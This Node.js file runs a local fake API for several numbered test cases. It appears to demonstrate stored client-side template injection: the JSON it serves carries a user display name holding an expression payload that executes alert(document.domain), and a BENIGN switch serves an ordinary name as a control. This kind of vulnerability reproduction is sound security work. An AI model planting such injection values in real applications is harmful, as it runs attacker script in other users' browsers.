// Fake API for cases 1, 2, 4 and 5. Run with `node backend.mjs`.
//
//   http://localhost:3000/api/doc.json      cases 1 and 2
//   http://localhost:3000/api/users         cases 4 and 5
//   http://localhost:3000/api/task.json     case 5
//
// The data already holds the attacker's value, as if it had been saved through an ordinary text
// field. It runs once per digest that evaluates it, so expect several alerts per load.
import {createServer} from 'node:http';

// BENIGN=1 serves an ordinary name instead: the same pages render it and nothing runs.
const PAYLOAD = process.env.BENIGN
  ? 'Mallory'
  : "{{constructor.constructor('alert(document.domain)')()}}";

// Cases 1 and 2: a document's owner.
const doc = {
  id: 'doc-1042',
  title: 'Q4 plan',
  name: PAYLOAD,
};

// Cases 4 and 5: the team directory. Mallory only edited their own display name.
const users = [
  {id: '1', name: 'Ada Lovelace'},
  {id: '2', name: PAYLOAD},
];

// Case 5: the task is assigned to Mallory.
const task = {id: 'task-7', ownerId: '2'};

const routes = {
  '/api/doc.json': doc,
  '/api/users': users,
  '/api/task.json': task,
};

createServer((req, res) => {
  const url = new URL(req.url, 'http://localhost:3000');
  const headers = {'content-type': 'application/json', 'access-control-allow-origin': '*'};

  if (routes[url.pathname]) {
    res.writeHead(200, headers);
    res.end(JSON.stringify(routes[url.pathname]));
  } else {
    res.writeHead(404, headers);
    res.end('{}');
  }
}).listen(3000, () =>
  console.log(
    'Backend running on http://localhost:3000' +
      (process.env.BENIGN ? '  (BENIGN control: ordinary names)' : '  (stored payload)'),
  ),
);
